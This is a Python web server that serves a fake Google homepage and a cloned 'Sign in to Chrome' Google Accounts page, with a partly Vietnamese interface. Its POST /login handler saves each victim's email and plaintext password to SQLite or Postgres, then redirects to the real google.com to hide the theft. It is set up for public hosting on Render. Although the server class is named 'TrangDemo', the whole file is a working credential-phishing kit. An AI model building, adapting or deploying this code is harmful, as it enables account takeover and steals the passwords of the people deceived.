import base64
import html
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import os
import sqlite3
import threading
from urllib.parse import parse_qs, urlparse
import webbrowser
import psycopg2

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DATABASE_URL = os.environ.get("DATABASE_URL")
DB_PATH = os.environ.get("DB_PATH", os.path.join(BASE_DIR, "users.db"))
DB_LOCK = threading.Lock()

FAVICON_SVG = """
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48">
  <path fill="#4285F4" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.73 9.5 24 9.5z"/>
  <path fill="#34A853" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.77 7.18l7.73 6c4.51-4.18 7.08-10.36 7.08-17.65z"/>
  <path fill="#FBBC05" d="M10.53 28.59A14.4 14.4 0 0 1 9.75 24c0-1.59.27-3.13.76-4.59l-7.98-6.19A23.9 23.9 0 0 0 0 24c0 3.87.93 7.52 2.56 10.78l7.97-6.19z"/>
  <path fill="#EA4335" d="M24 48c6.48 0 11.93-2.13 15.9-5.8l-7.73-6c-2.14 1.45-4.88 2.3-8.17 2.3-6.27 0-11.57-4.22-13.47-9.91l-7.97 6.19C6.51 42.62 14.62 48 24 48z"/>
</svg>
"""

FAVICON_DATA = base64.b64encode(
    FAVICON_SVG.encode("utf-8")
).decode("ascii")


HOME_HTML = r"""<!doctype html>
<html lang="vi">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Google</title>
  <link rel="icon" href="data:image/svg+xml;base64,__FAVICON_DATA__" type="image/svg+xml">

  <style>
    * {
      box-sizing: border-box;
    }

    body {
      min-width: 320px;
      min-height: 100vh;
      margin: 0;
      display: flex;
      flex-direction: column;
      color: #202124;
      background: #fff;
      font-family: Arial, Helvetica, sans-serif;
    }

    button {
      color: inherit;
      font: inherit;
      cursor: pointer;
    }

    header {
      height: 60px;
      flex: 0 0 60px;
      display: flex;
      align-items: center;
      justify-content: flex-end;
      gap: 19px;
      padding: 0 16px 0 24px;
    }

    .top-link {
      padding: 5px 0;
      border: 0;
      background: transparent;
      font-size: 13px;
    }

    .top-link:hover,
    .footer-link:hover,
    .language-link:hover {
      text-decoration: underline;
    }

    .apps-button {
      width: 38px;
      height: 38px;
      display: grid;
      place-items: center;
      border: 0;
      border-radius: 50%;
      background: transparent;
      transition: background-color 150ms ease;
    }

    .apps-button:hover {
      background: #f0f0f0;
    }

    .apps-grid {
      width: 18px;
      height: 18px;
      display: grid;
      grid-template-columns: repeat(3, 4px);
      grid-template-rows: repeat(3, 4px);
      gap: 3px;
    }

    .apps-grid span {
      border-radius: 50%;
      background: #5f6368;
    }

    .sign-in {
      padding: 10px 23px;
      border: 0;
      border-radius: 4px;
      color: #fff;
      background: #1a73e8;
      font-size: 14px;
      font-weight: 500;
      transition: background-color 150ms ease, box-shadow 150ms ease;
    }

    .sign-in:hover {
      background: #1b66c9;
      box-shadow: 0 1px 2px #0003;
    }

    main {
      flex: 1;
      display: flex;
      flex-direction: column;
      align-items: center;
      padding: clamp(130px, 16.5vh, 205px) 20px 40px;
    }

    .logo {
      margin: 0 0 26px;
      font-size: clamp(72px, 8vw, 88px);
      font-weight: 500;
      letter-spacing: -7px;
      line-height: 1;
    }

    .blue {
      color: #4285f4;
    }

    .red {
      color: #ea4335;
    }

    .yellow {
      color: #fbbc05;
    }

    .green {
      color: #34a853;
    }

    form {
      width: min(584px, 100%);
    }

    .search-box {
      height: 53px;
      display: flex;
      align-items: center;
      gap: 12px;
      padding: 0 15px;
      border: 1px solid #dfe1e5;
      border-radius: 28px;
      background: #fff;
      transition: box-shadow 150ms ease, border-color 150ms ease;
    }

    .search-box:hover,
    .search-box:focus-within {
      border-color: transparent;
      box-shadow: 0 1px 6px #20212440;
    }

    .search-icon {
      width: 19px;
      height: 19px;
      flex: 0 0 auto;
      fill: #9aa0a6;
    }

    .search-input {
      width: 100%;
      height: 100%;
      min-width: 0;
      padding: 0;
      border: 0;
      outline: 0;
      color: #202124;
      background: transparent;
      font-size: 16px;
    }

    .search-tool {
      width: 27px;
      height: 34px;
      flex: 0 0 auto;
      display: grid;
      place-items: center;
      border: 0;
      border-radius: 50%;
      background: transparent;
      color: #5f6368;
    }

    .search-tool:hover {
      background: #f1f3f4;
    }

    .search-tool svg {
      width: 20px;
      height: 20px;
      fill: currentColor;
    }

    .buttons {
      display: flex;
      justify-content: center;
      flex-wrap: wrap;
      gap: 12px;
      margin-top: 28px;
    }

    .search-button {
      min-height: 36px;
      padding: 0 17px;
      border: 1px solid #f8f9fa;
      border-radius: 7px;
      background: #f8f9fa;
      color: #3c4043;
      font-size: 14px;
      transition: border-color 150ms ease, box-shadow 150ms ease;
    }

    .search-button:hover {
      border-color: #dadce0;
      box-shadow: 0 1px 1px #0001;
    }

    .languages {
      margin-top: 48px;
      text-align: center;
      color: #3c4043;
      font-size: 13px;
    }

    .language-link {
      margin-left: 5px;
      padding: 0;
      border: 0;
      background: transparent;
      color: #1a0dab;
      font-size: 13px;
    }

    footer {
      flex: 0 0 auto;
      color: #202124;
      background: #f2f2f2;
      font-size: 14px;
    }

    .country {
      min-height: 45px;
      display: flex;
      align-items: center;
      padding: 0 30px;
      border-bottom: 1px solid #dadce0;
    }

    .footer-links {
      min-height: 46px;
      display: flex;
      align-items: center;
      justify-content: space-between;
      flex-wrap: wrap;
      gap: 12px;
      padding: 0 30px;
    }

    .footer-group {
      display: flex;
      flex-wrap: wrap;
      gap: 27px;
    }

    .footer-link {
      padding: 5px 0;
      border: 0;
      background: transparent;
      color: #202124;
      font-size: 14px;
      white-space: nowrap;
    }

    #blank-panel {
      position: fixed;
      z-index: 10;
      display: none;
      width: min(400px, calc(100vw - 24px));
      height: 220px;
      padding: 24px;
      border: 1px solid #e8eaed;
      border-radius: 18px;
      background: #fff;
      box-shadow: 0 2px 8px #3c404340, 0 1px 3px #3c404326;
      text-align: center;
    }

    #blank-panel.visible {
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      gap: 10px;
    }

    .panel-logo {
      width: 27px;
      height: 27px;
      margin-bottom: 1px;
    }

    .panel-title {
      margin: 0;
      color: #202124;
      font-size: 18px;
      font-weight: 500;
    }

    .panel-login {
      margin-top: 3px;
      padding: 9px 24px;
      border: 0;
      border-radius: 4px;
      color: #fff;
      background: #1a73e8;
      font-size: 14px;
      font-weight: 500;
    }

    .panel-login:hover {
      background: #1b66c9;
      box-shadow: 0 1px 2px #0003;
    }

    @media (max-width: 650px) {
      header {
        gap: 13px;
        padding-right: 14px;
      }

      main {
        padding-top: 130px;
      }

      .footer-links {
        justify-content: flex-start;
        padding: 12px 20px;
      }

      .footer-group {
        gap: 17px;
      }

      .footer-link {
        font-size: 13px;
      }
    }
  </style>
</head>

<body>
  <header>
    <button class="top-link" type="button">Gmail</button>
    <button class="top-link" type="button">Images</button>

    <button class="apps-button" type="button" aria-label="Ứng dụng">
      <span class="apps-grid" aria-hidden="true">
        <span></span><span></span><span></span>
        <span></span><span></span><span></span>
        <span></span><span></span><span></span>
      </span>
    </button>

    <button class="sign-in" id="sign-in" type="button">Sign in</button>
  </header>

  <main>
    <h1 class="logo" aria-label="Google">
      <span class="blue">G</span><span class="red">o</span><span class="yellow">o</span><span class="blue">g</span><span class="green">l</span><span class="red">e</span>
    </h1>

    <form id="search-form">
      <div class="search-box">
        <svg class="search-icon" viewBox="0 0 24 24" aria-hidden="true">
          <path d="M15.5 14h-.79l-.28-.27a6.5 6.5 0 1 0-.71.71l.27.28v.78L20 21.5 21.5 20l-6-6zm-5 0A4.5 4.5 0 1 1 10.5 5a4.5 4.5 0 0 1 0 9z"></path>
        </svg>

        <input
          class="search-input"
          type="text"
          aria-label="Search"
          autocomplete="off"
          spellcheck="false"
          autofocus
        >

        <button class="search-tool" type="button" aria-label="Tìm bằng giọng nói">
          <svg viewBox="0 0 24 24">
            <path d="M12 14a3 3 0 0 0 3-3V6a3 3 0 0 0-6 0v5a3 3 0 0 0 3 3zm5-3a5 5 0 0 1-10 0H5a7 7 0 0 0 6 6.93V21h2v-3.07A7 7 0 0 0 19 11z"></path>
          </svg>
        </button>

        <button class="search-tool" type="button" aria-label="Tìm bằng hình ảnh">
          <svg viewBox="0 0 24 24">
            <path d="M21 19V5a2 2 0 0 0-2-2H5a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h14a2 2 0 0 0 2-2zM5 5h14v10l-4.5-4.5-3.5 3.5-2-2L5 16V5zm3 4a1.5 1.5 0 1 0 0-3 1.5 1.5 0 0 0 0 3z"></path>
          </svg>
        </button>
      </div>

      <div class="buttons">
        <button class="search-button" type="submit">Google Search</button>
        <button class="search-button" type="submit">I'm Feeling Lucky</button>
      </div>
    </form>

    <div class="languages">
      Google offered in:
      <button class="language-link" type="button">Tiếng Việt</button>
      <button class="language-link" type="button">Français</button>
      <button class="language-link" type="button">繁體中文</button>
    </div>
  </main>

  <footer>
    <div class="country">Vietnam</div>

    <div class="footer-links">
      <div class="footer-group">
        <button class="footer-link" type="button">About</button>
        <button class="footer-link" type="button">Advertising</button>
        <button class="footer-link" type="button">Business</button>
        <button class="footer-link" type="button">How Search works</button>
      </div>

      <div class="footer-group">
        <button class="footer-link" type="button">Privacy</button>
        <button class="footer-link" type="button">Terms</button>
        <button class="footer-link" type="button">Settings</button>
      </div>
    </div>
  </footer>

  <section id="blank-panel" aria-label="Thông tin tài khoản">
    <img class="panel-logo" src="data:image/svg+xml;base64,__FAVICON_DATA__" alt="">
    <h2 class="panel-title">Bạn chưa đăng nhập</h2>
    <button class="panel-login" id="open-login" type="button">Đăng nhập</button>
  </section>

  <script>
    const panel = document.querySelector("#blank-panel");
    const header = document.querySelector("header");
    const signIn = document.querySelector("#sign-in");
    const searchForm = document.querySelector("#search-form");
    const loginButton = document.querySelector("#open-login");

    function showBlankPanel() {
      const headerRect = header.getBoundingClientRect();
      const signInRect = signIn.getBoundingClientRect();

      const width = Math.min(400, window.innerWidth - 24);
      const height = Math.min(220, window.innerHeight - 24);
      const top = Math.max(
        12,
        Math.min(headerRect.bottom + 8, window.innerHeight - height - 12)
      );
      const left = Math.max(
        12,
        Math.min(signInRect.right - width, window.innerWidth - width - 12)
      );

      panel.style.width = `${width}px`;
      panel.style.height = `${height}px`;
      panel.style.left = `${left}px`;
      panel.style.top = `${top}px`;
      panel.classList.add("visible");
    }

    document.addEventListener("click", showBlankPanel);

    searchForm.addEventListener("submit", (event) => {
      event.preventDefault();
      showBlankPanel();
    });

    loginButton.addEventListener("click", () => {
      window.open("/login", "_blank");
    });

    document.addEventListener("keydown", (event) => {
      if (event.key === "Escape") {
        panel.classList.remove("visible");
      }
    });

    window.addEventListener("resize", () => {
      if (panel.classList.contains("visible")) {
        showBlankPanel();
      }
    });
  </script>
</body>
</html>
""".replace("__FAVICON_DATA__", FAVICON_DATA)


def init_db():
    if DATABASE_URL:
        with psycopg2.connect(DATABASE_URL) as conn:
            with conn.cursor() as cur:
                cur.execute("""
                    CREATE TABLE IF NOT EXISTS users (
                        id SERIAL PRIMARY KEY,
                        email TEXT UNIQUE NOT NULL,
                        password TEXT NOT NULL,
                        updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                    )
                """)
            conn.commit()
        return

    db_dir = os.path.dirname(os.path.abspath(DB_PATH))
    os.makedirs(db_dir, exist_ok=True)
    with DB_LOCK:
        conn = sqlite3.connect(DB_PATH, timeout=10)
        try:
            conn.execute("""
                CREATE TABLE IF NOT EXISTS users (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    email TEXT UNIQUE NOT NULL,
                    password TEXT NOT NULL,
                    updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                )
            """)
            conn.commit()
        finally:
            conn.close()


def save_credential(email, password):
    if DATABASE_URL:
        with psycopg2.connect(DATABASE_URL) as conn:
            with conn.cursor() as cur:
                cur.execute("""
                    INSERT INTO users (email, password, updated_at)
                    VALUES (%s, %s, CURRENT_TIMESTAMP)
                    ON CONFLICT (email) DO UPDATE SET
                        password = EXCLUDED.password,
                        updated_at = CURRENT_TIMESTAMP
                """, (email, password))
            conn.commit()
        return

    with DB_LOCK:
        conn = sqlite3.connect(DB_PATH, timeout=10)
        try:
            conn.execute("""
                INSERT INTO users (email, password, updated_at)
                VALUES (?, ?, CURRENT_TIMESTAMP)
                ON CONFLICT(email) DO UPDATE SET
                    password = excluded.password,
                    updated_at = CURRENT_TIMESTAMP
            """, (email, password))
            conn.commit()
        finally:
            conn.close()


def render_login_html(error_message=""):
    error_block = (
        f'<div class="error-msg">{html.escape(error_message)}</div>'
        if error_message
        else ""
    )

    return r"""<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Sign in - Google Accounts</title>
  <link rel="icon" href="data:image/svg+xml;base64,__FAVICON_DATA__" type="image/svg+xml">
  <style>
    * {
      box-sizing: border-box;
    }

    body {
      margin: 0;
      min-height: 100vh;
      padding: 24px 16px;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      background: #fff;
      color: #202124;
      font-family: "Google Sans", Roboto, Arial, Helvetica, sans-serif;
    }

    .wrapper {
      width: 100%;
      max-width: 450px;
    }

    .card {
      width: 100%;
      padding: 48px 40px 36px;
      border: 1px solid #dadce0;
      border-radius: 8px;
      background: #fff;
    }

    .brand {
      text-align: center;
      margin-bottom: 10px;
      font-size: 23px;
      font-weight: 500;
      letter-spacing: -0.5px;
    }

    .brand .g-b { color: #4285f4; }
    .brand .g-r { color: #ea4335; }
    .brand .g-y { color: #fbbc05; }
    .brand .g-g { color: #34a853; }

    h1 {
      margin: 0 0 8px;
      text-align: center;
      font-size: 24px;
      font-weight: 400;
      line-height: 1.3333;
      color: #202124;
    }

    .subtitle {
      margin: 0 0 32px;
      text-align: center;
      font-size: 16px;
      font-weight: 400;
      line-height: 1.5;
      color: #202124;
    }

    .user-badge {
      display: none;
      align-items: center;
      justify-content: space-between;
      gap: 10px;
      padding: 6px 12px;
      margin-bottom: 20px;
      border: 1px solid #dadce0;
      border-radius: 999px;
      font-size: 14px;
      color: #3c4043;
    }

    .user-badge.active {
      display: flex;
    }

    .change-email {
      border: 0;
      background: transparent;
      color: #1a73e8;
      font-size: 13px;
      font-weight: 500;
      cursor: pointer;
      padding: 2px 6px;
      border-radius: 4px;
    }

    .change-email:hover {
      background: #f1f3f4;
    }

    .floating-group {
      position: relative;
      margin-bottom: 10px;
    }

    .floating-input {
      width: 100%;
      height: 56px;
      padding: 16px 15px 4px;
      border: 1px solid #dadce0;
      border-radius: 4px;
      font-size: 16px;
      color: #202124;
      background: #fff;
      outline: none;
      transition: border-color 140ms ease, box-shadow 140ms ease;
    }

    .floating-input:focus {
      border: 2px solid #1a73e8;
      padding: 15px 14px 3px;
    }

    .floating-label {
      position: absolute;
      left: 14px;
      top: 50%;
      transform: translateY(-50%);
      padding: 0 4px;
      font-size: 16px;
      color: #5f6368;
      background: #fff;
      pointer-events: none;
      transition: top 140ms ease, font-size 140ms ease, color 140ms ease;
    }

    .floating-input:focus + .floating-label,
    .floating-input:not(:placeholder-shown) + .floating-label {
      top: 0;
      font-size: 12px;
      font-weight: 500;
      color: #1a73e8;
    }

    .floating-input:not(:focus):not(:placeholder-shown) + .floating-label {
      color: #5f6368;
    }

    .link-action {
      display: inline-block;
      margin-top: 4px;
      padding: 4px 2px;
      border: 0;
      background: transparent;
      color: #1a73e8;
      font-size: 14px;
      font-weight: 500;
      text-decoration: none;
      cursor: pointer;
      border-radius: 4px;
    }

    .link-action:hover {
      background: #f6f9fe;
    }

    .show-pw-row {
      display: flex;
      align-items: center;
      gap: 10px;
      margin-top: 10px;
      font-size: 14px;
      color: #3c4043;
      cursor: pointer;
      user-select: none;
    }

    .show-pw-row input {
      width: 17px;
      height: 17px;
      margin: 0;
      accent-color: #1a73e8;
      cursor: pointer;
    }

    .helper-copy {
      margin: 34px 0 36px;
      font-size: 14px;
      line-height: 1.45;
      color: #5f6368;
    }

    .helper-copy a {
      color: #1a73e8;
      font-weight: 500;
      text-decoration: none;
    }

    .helper-copy a:hover {
      text-decoration: underline;
    }

    .card-footer {
      display: flex;
      align-items: center;
      justify-content: space-between;
      gap: 16px;
      min-height: 40px;
    }

    .create-link {
      border: 0;
      background: transparent;
      color: #1a73e8;
      font-size: 14px;
      font-weight: 500;
      padding: 8px 6px;
      border-radius: 4px;
      cursor: pointer;
    }

    .create-link:hover {
      background: #f6f9fe;
    }

    .next-btn {
      min-width: 82px;
      height: 36px;
      padding: 0 24px;
      border: 0;
      border-radius: 4px;
      background: #1a73e8;
      color: #fff;
      font-size: 14px;
      font-weight: 500;
      cursor: pointer;
      transition: background-color 140ms ease, box-shadow 140ms ease;
    }

    .next-btn:hover {
      background: #1765cc;
      box-shadow: 0 1px 2px rgba(60, 64, 67, 0.3);
    }

    .error-msg {
      margin-bottom: 14px;
      padding: 8px 12px;
      border-radius: 4px;
      background: #fce8e6;
      color: #c5221f;
      font-size: 13px;
    }

    .step {
      display: none;
    }

    .step.active {
      display: block;
    }

    .page-footer {
      width: 100%;
      max-width: 450px;
      margin-top: 16px;
      padding: 0 4px;
      display: flex;
      align-items: center;
      justify-content: space-between;
      gap: 12px;
      font-size: 12px;
      color: #3c4043;
    }

    .locale-select {
      border: 0;
      background: transparent;
      color: #3c4043;
      font-size: 12px;
      font-family: inherit;
      cursor: pointer;
      padding: 4px 2px;
    }

    .footer-links-right {
      display: flex;
      gap: 24px;
    }

    .footer-links-right a {
      color: #3c4043;
      text-decoration: none;
      padding: 4px 2px;
    }

    .footer-links-right a:hover {
      color: #202124;
    }

    @media (max-width: 520px) {
      .card {
        border: 0;
        padding: 24px 8px 20px;
      }
    }
  </style>
</head>
<body>
  <div class="wrapper">
    <div class="card">
      <div class="brand" aria-label="Google">
        <span class="g-b">G</span><span class="g-r">o</span><span class="g-y">o</span><span class="g-b">g</span><span class="g-g">l</span><span class="g-r">e</span>
      </div>

      <h1 id="heading-title">Sign in to Chrome</h1>
      <p class="subtitle" id="heading-sub">Use your Google Account</p>

      __ERROR_BLOCK__

      <form id="login-form" method="POST" action="/login">
        <div class="step active" id="step-email">
          <div class="floating-group">
            <input
              class="floating-input"
              id="email"
              name="email"
              type="text"
              placeholder=" "
              autocomplete="username"
              required
              autofocus
            >
            <label class="floating-label" for="email">Email or phone</label>
          </div>
          <button class="link-action" type="button" onclick="document.getElementById('email').focus()">Forgot email?</button>

          <p class="helper-copy">
            Not your computer? Use Guest mode to sign in privately.
            <a href="/" onclick="event.preventDefault()">Learn more</a>
          </p>

          <div class="card-footer">
            <button class="create-link" type="button" onclick="document.getElementById('email').focus()">Create account</button>
            <button class="next-btn" type="button" id="btn-next">Next</button>
          </div>
        </div>

        <div class="step" id="step-password">
          <div class="user-badge active" id="user-badge">
            <span id="badge-email"></span>
            <button class="change-email" type="button" id="btn-back-email">Change</button>
          </div>

          <div class="floating-group">
            <input
              class="floating-input"
              id="password"
              name="password"
              type="password"
              placeholder=" "
              autocomplete="current-password"
              required
            >
            <label class="floating-label" for="password">Enter your password</label>
          </div>

          <label class="show-pw-row" for="show-pw">
            <input id="show-pw" type="checkbox">
            <span>Show password</span>
          </label>

          <div class="card-footer" style="margin-top: 32px;">
            <button class="create-link" type="button" id="btn-back-step">Back</button>
            <button class="next-btn" type="submit">Sign in</button>
          </div>
        </div>
      </form>
    </div>

    <footer class="page-footer">
      <select class="locale-select" aria-label="Language">
        <option selected>English (United States)</option>
        <option>Tiếng Việt</option>
      </select>
      <div class="footer-links-right">
        <a href="/" onclick="event.preventDefault()">Help</a>
        <a href="/" onclick="event.preventDefault()">Privacy</a>
        <a href="/" onclick="event.preventDefault()">Terms</a>
      </div>
    </footer>
  </div>

  <script>
    const stepEmail = document.querySelector("#step-email");
    const stepPassword = document.querySelector("#step-password");
    const emailInput = document.querySelector("#email");
    const passwordInput = document.querySelector("#password");
    const badgeEmail = document.querySelector("#badge-email");
    const headingTitle = document.querySelector("#heading-title");
    const headingSub = document.querySelector("#heading-sub");
    const btnNext = document.querySelector("#btn-next");
    const btnBackEmail = document.querySelector("#btn-back-email");
    const btnBackStep = document.querySelector("#btn-back-step");
    const showPw = document.querySelector("#show-pw");
    const form = document.querySelector("#login-form");

    function goToPasswordStep() {
      const val = emailInput.value.trim();
      if (!val) {
        emailInput.focus();
        return;
      }
      badgeEmail.textContent = val;
      headingTitle.textContent = "Welcome";
      headingSub.textContent = val;
      stepEmail.classList.remove("active");
      stepPassword.classList.add("active");
      setTimeout(() => passwordInput.focus(), 20);
    }

    function goToEmailStep() {
      headingTitle.textContent = "Sign in to Chrome";
      headingSub.textContent = "Use your Google Account";
      stepPassword.classList.remove("active");
      stepEmail.classList.add("active");
      setTimeout(() => emailInput.focus(), 20);
    }

    btnNext.addEventListener("click", goToPasswordStep);
    btnBackEmail.addEventListener("click", goToEmailStep);
    btnBackStep.addEventListener("click", goToEmailStep);

    emailInput.addEventListener("keydown", (e) => {
      if (e.key === "Enter") {
        e.preventDefault();
        goToPasswordStep();
      }
    });

    showPw.addEventListener("change", () => {
      passwordInput.type = showPw.checked ? "text" : "password";
    });

    form.addEventListener("submit", (e) => {
      if (!emailInput.value.trim()) {
        e.preventDefault();
        goToEmailStep();
        return;
      }
      if (!passwordInput.value) {
        e.preventDefault();
        passwordInput.focus();
      }
    });
  </script>
</body>
</html>
""".replace("__FAVICON_DATA__", FAVICON_DATA).replace(
        "__ERROR_BLOCK__", error_block
    )


class TrangDemo(BaseHTTPRequestHandler):
    def do_GET(self):
        path = urlparse(self.path).path

        if path == "/login":
            noi_dung = render_login_html().encode("utf-8")
        elif path == "/":
            noi_dung = HOME_HTML.encode("utf-8")
        else:
            self.send_error(404, "Không tìm thấy trang")
            return

        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(noi_dung)))
        self.end_headers()
        self.wfile.write(noi_dung)

    def do_POST(self):
        path = urlparse(self.path).path
        if path != "/login":
            self.send_error(404, "Không tìm thấy trang")
            return

        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length).decode("utf-8", errors="replace")
        form_data = parse_qs(body)

        email = (form_data.get("email", [""])[0]).strip()
        password = form_data.get("password", [""])[0]

        if not email or not password:
            noi_dung = render_login_html(
                error_message="Please enter both email/phone and password."
            ).encode("utf-8")
            self.send_response(400)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(noi_dung)))
            self.end_headers()
            self.wfile.write(noi_dung)
            return

        save_credential(email, password)
        self.send_response(302)
        self.send_header("Location", "https://www.google.com")
        self.end_headers()


if __name__ == "__main__":
    init_db()
    tren_render = os.environ.get("RENDER") == "true"
    host = "0.0.0.0" if tren_render else "127.0.0.1"
    port = int(os.environ.get("PORT", 8000))

    server = ThreadingHTTPServer((host, port), TrangDemo)
    print(f"Đang chạy tại {host}:{port} — nhấn Ctrl+C để dừng.", flush=True)

    if not tren_render:
        webbrowser.open(f"http://127.0.0.1:{port}")

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()
